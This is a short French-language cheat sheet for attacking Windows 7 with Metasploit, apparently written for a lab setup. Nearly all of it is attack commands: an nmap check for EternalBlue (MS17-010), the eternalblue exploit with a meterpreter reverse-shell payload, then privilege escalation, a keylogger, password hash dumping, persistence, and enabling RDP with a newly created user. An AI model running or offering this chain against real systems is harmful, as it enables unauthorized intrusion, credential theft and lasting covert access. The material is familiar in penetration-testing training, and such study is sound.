# Cheatsheet Metasploit - Windows 7

##  Reconnaissance
`nmap -PA <IP>` # Scan TCP rapide 
`nmap -p445 --script smb-vuln-ms17-010 <IP>` # Scan EternalBlue

##  Metasploit - Exploitation

`msfconsole` # Lancer Metasploit
`search ms17-010` # Chercher l'exploit
`use exploit/windows/smb/ms17_010_eternalblue` # Charger exploit
`set RHOSTS <IP>` # Définir cible
`set LHOST <IP>` # Définir votre IP
`set PAYLOAD windows/meterpreter/reverse_tcp` # Définir payload
 `run` ou `exploit`  Lancer 

## 💻 Meterpreter - Post-exploitation


 `sysinfo` # Infos système 
 `getuid` # Utilisateur actuel 
 `getsystem`  # Privilèges SYSTEM 
 `run vnc`  # Voir le bureau 
 `screenshot` # # Capture écran 
 `shell`  # Shell Windows 
 `background`  # Mettre en arrière-plan 
 `sessions -i 1`  # Revenir à session 
 `keyscan_start`  # Keylogger 
 `hashdump`  # Mots de passe 
 `run persistence -U`  # Persistance 

## 🖥️ RDP - Accès graphique

-
 `run getgui -e`  # Activer RDP 
 `run getgui -u user -p pass`  # Créer utilisateur 
 `xfreerdp /v:<IP> /u:user /p:pass`  # Connexion RDP 

## ⚠️ Dépannage
 Problème  Solution 
--------------------
 Host unreachable  Vérifier réseau Host-Only 
 Target not vulnerable  Désactiver firewall Windows 
 x64 vs x86 error  `set PAYLOAD windows/meterpreter/reverse_tcp` 